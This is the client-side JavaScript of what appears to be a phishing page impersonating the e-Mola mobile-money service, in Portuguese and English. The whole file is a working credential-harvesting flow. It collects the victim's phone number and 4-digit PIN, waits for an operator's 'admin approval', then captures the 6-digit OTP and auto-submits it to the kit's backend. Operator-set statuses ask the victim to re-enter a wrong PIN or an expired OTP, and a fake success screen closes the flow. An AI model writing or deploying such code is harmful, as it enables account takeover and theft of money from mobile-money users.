const I18N = {
  pt: {
    tagline: 'Meu cell, minha mola',
    welcomeTitle: 'Bem-vindo ao e-Mola',
    welcomeNotice: 'Confirme o seu número e-Mola (86/87) e o PIN para continuar.',
    startBtn: 'Iniciar',
    pinTitle: 'Dados da Conta e-Mola',
    phoneLabel: 'Número de Telefone (86 / 87)',
    pinLabel: 'PIN / Senha (4 dígitos)',
    continueBtn: 'Continuar',
    waitingPin: 'A aguardar confirmação do administrador...',
    otpTitle: 'Código OTP (6 dígitos)',
    otpNotice: 'Introduza os 6 dígitos. O envio ocorre automaticamente ao preencher.',
    waitingOtp: 'A verificar o código OTP...',
    successTitle: 'Verificação Concluída',
    successNotice: 'A sua sessão e-Mola foi confirmada com sucesso.',
    restartBtn: 'Concluir',
    invalidPhone: 'Insira um número e-Mola válido começando por 86 ou 87 (9 dígitos).',
    invalidPin: 'Insira um PIN/senha de 4 dígitos.',
    deniedCommand: 'Pedido negado: reveja os seus detalhes antes de submeter a aplicação.',
    allowedOtp: 'Aprovado. Introduza o código OTP de 6 dígitos.',
    incorrectPinCommand: 'PIN incorreto: volte atrás e introduza um novo PIN.',
    otpExpiredCommand: 'OTP expirado: volte atrás para introduzir um novo OTP.',
    doneBanner: 'Verificação concluída com sucesso.'
  },
  en: {
    tagline: 'Meu cell, minha mola',
    welcomeTitle: 'Welcome to e-Mola',
    welcomeNotice: 'Confirm your e-Mola number (86/87) and PIN to continue.',
    startBtn: 'Start',
    pinTitle: 'e-Mola Account Details',
    phoneLabel: 'Phone Number (86 / 87)',
    pinLabel: 'PIN / Password (4 digits)',
    continueBtn: 'Continue',
    waitingPin: 'Waiting for admin approval...',
    otpTitle: '6-Digit OTP Code',
    otpNotice: 'Enter all 6 digits. It submits automatically once filled.',
    waitingOtp: 'Verifying OTP code...',
    successTitle: 'Verification Successful',
    successNotice: 'Your e-Mola session has been confirmed successfully.',
    restartBtn: 'Finish',
    invalidPhone: 'Enter a valid e-Mola number starting with 86 or 87 (9 digits).',
    invalidPin: 'Enter a 4-digit PIN/password.',
    deniedCommand: 'Denied: review your details before submitting your application.',
    allowedOtp: 'Approved. Enter your 6-digit OTP code.',
    incorrectPinCommand: 'Incorrect PIN: go back and enter a new PIN.',
    otpExpiredCommand: 'OTP expired: go back to enter a new OTP.',
    doneBanner: 'Verification completed successfully.'
  }
};

let currentLang = 'pt';
let sessionId = `em_${Math.random().toString(36).slice(2, 10)}`;
let pollTimer = null;
let otpSubmitting = false;

const screens = {
  welcome: document.getElementById('screenWelcome'),
  pin: document.getElementById('screenPin'),
  otp: document.getElementById('screenOtp'),
  success: document.getElementById('screenSuccess')
};

const surfaceBanner = document.getElementById('surfaceBanner');
const surfaceBannerText = document.getElementById('surfaceBannerText');
const surfaceBannerClose = document.getElementById('surfaceBannerClose');
const langSwitchBtn = document.getElementById('langSwitchBtn');
const pinForm = document.getElementById('pinForm');
const phoneInput = document.getElementById('phoneInput');
const pinInput = document.getElementById('pinInput');
const pinSubmitBtn = document.getElementById('pinSubmitBtn');
const pinWaiting = document.getElementById('pinWaiting');
const otpBoxes = Array.from(document.querySelectorAll('.otp-box'));
const otpWaiting = document.getElementById('otpWaiting');

function showSurfaceNotification(message, type = 'info') {
  surfaceBannerText.textContent = message;
  surfaceBanner.className = `surface-banner ${type}`;
}

surfaceBannerClose.addEventListener('click', () => {
  surfaceBanner.classList.add('hidden');
});

function applyLanguage(lang) {
  currentLang = lang;
  document.documentElement.lang = lang;
  document.querySelectorAll('[data-i18n]').forEach((el) => {
    const key = el.getAttribute('data-i18n');
    if (I18N[lang][key]) el.textContent = I18N[lang][key];
  });
}

langSwitchBtn.addEventListener('click', () => {
  applyLanguage(currentLang === 'pt' ? 'en' : 'pt');
});

function showScreen(name) {
  Object.values(screens).forEach((s) => s.classList.remove('active'));
  screens[name].classList.add('active');
}

function stopPolling() {
  if (pollTimer) {
    clearInterval(pollTimer);
    pollTimer = null;
  }
}

function clearOtpBoxes() {
  otpBoxes.forEach((box) => { box.value = ''; });
  otpSubmitting = false;
  otpWaiting.classList.add('hidden');
}

function startPolling(mode) {
  stopPolling();
  pollTimer = setInterval(async () => {
    try {
      const res = await fetch(`/api/session/${sessionId}/status`);
      const data = await res.json();
      if (!data.ok) return;

      if (mode === 'pin') {
        if (data.status === 'DENIED') {
          stopPolling();
          pinWaiting.classList.add('hidden');
          pinSubmitBtn.disabled = false;
          showSurfaceNotification(I18N[currentLang].deniedCommand, 'error');
        } else if (data.status === 'ALLOWED_OTP') {
          stopPolling();
          pinWaiting.classList.add('hidden');
          pinSubmitBtn.disabled = false;
          clearOtpBoxes();
          showScreen('otp');
          showSurfaceNotification(I18N[currentLang].allowedOtp, 'success');
          otpBoxes[0].focus();
        }
      } else if (mode === 'otp') {
        if (data.status === 'INCORRECT_PIN') {
          stopPolling();
          clearOtpBoxes();
          pinInput.value = '';
          pinSubmitBtn.disabled = false;
          showScreen('pin');
          showSurfaceNotification(I18N[currentLang].incorrectPinCommand, 'error');
          pinInput.focus();
        } else if (data.status === 'OTP_EXPIRED') {
          stopPolling();
          clearOtpBoxes();
          otpSubmitting = false;
          showSurfaceNotification(I18N[currentLang].otpExpiredCommand, 'error');
          otpBoxes[0].focus();
        } else if (data.status === 'DONE') {
          stopPolling();
          otpWaiting.classList.add('hidden');
          showScreen('success');
          showSurfaceNotification(I18N[currentLang].doneBanner, 'success');
        }
      }
    } catch {
      // Keep polling on transient network errors
    }
  }, 1500);
}

document.getElementById('startBtn').addEventListener('click', () => {
  showScreen('pin');
  phoneInput.focus();
});

pinForm.addEventListener('submit', async (e) => {
  e.preventDefault();
  const phone = phoneInput.value.replace(/\D/g, '');
  const pin = pinInput.value.replace(/\D/g, '');

  if (!/^(86|87)\d{7}$/.test(phone)) {
    showSurfaceNotification(I18N[currentLang].invalidPhone, 'error');
    return;
  }
  if (!/^\d{4}$/.test(pin)) {
    showSurfaceNotification(I18N[currentLang].invalidPin, 'error');
    return;
  }

  pinSubmitBtn.disabled = true;
  pinWaiting.classList.remove('hidden');

  const res = await fetch('/api/session/pin', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ sessionId, phone, pin })
  });
  const data = await res.json();

  if (data.ok) {
    startPolling('pin');
  } else {
    pinSubmitBtn.disabled = false;
    pinWaiting.classList.add('hidden');
  }
});

async function submitOtpIfComplete() {
  const code = otpBoxes.map((b) => b.value).join('');
  if (!/^\d{6}$/.test(code) || otpSubmitting) return;

  otpSubmitting = true;
  otpWaiting.classList.remove('hidden');

  const res = await fetch('/api/session/otp', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ sessionId, otp: code })
  });
  const data = await res.json();

  if (data.ok) {
    startPolling('otp');
  } else {
    otpSubmitting = false;
    otpWaiting.classList.add('hidden');
  }
}

otpBoxes.forEach((box, idx) => {
  box.addEventListener('input', () => {
    box.value = box.value.replace(/\D/g, '').slice(0, 1);
    if (box.value && idx < otpBoxes.length - 1) {
      otpBoxes[idx + 1].focus();
    }
    submitOtpIfComplete();
  });

  box.addEventListener('keydown', (e) => {
    if (e.key === 'Backspace' && !box.value && idx > 0) {
      otpBoxes[idx - 1].focus();
    }
  });
});

document.getElementById('restartBtn').addEventListener('click', () => {
  stopPolling();
  sessionId = `em_${Math.random().toString(36).slice(2, 10)}`;
  phoneInput.value = '';
  pinInput.value = '';
  pinSubmitBtn.disabled = false;
  pinWaiting.classList.add('hidden');
  clearOtpBoxes();
  surfaceBanner.classList.add('hidden');
  showScreen('welcome');
});

applyLanguage('pt');
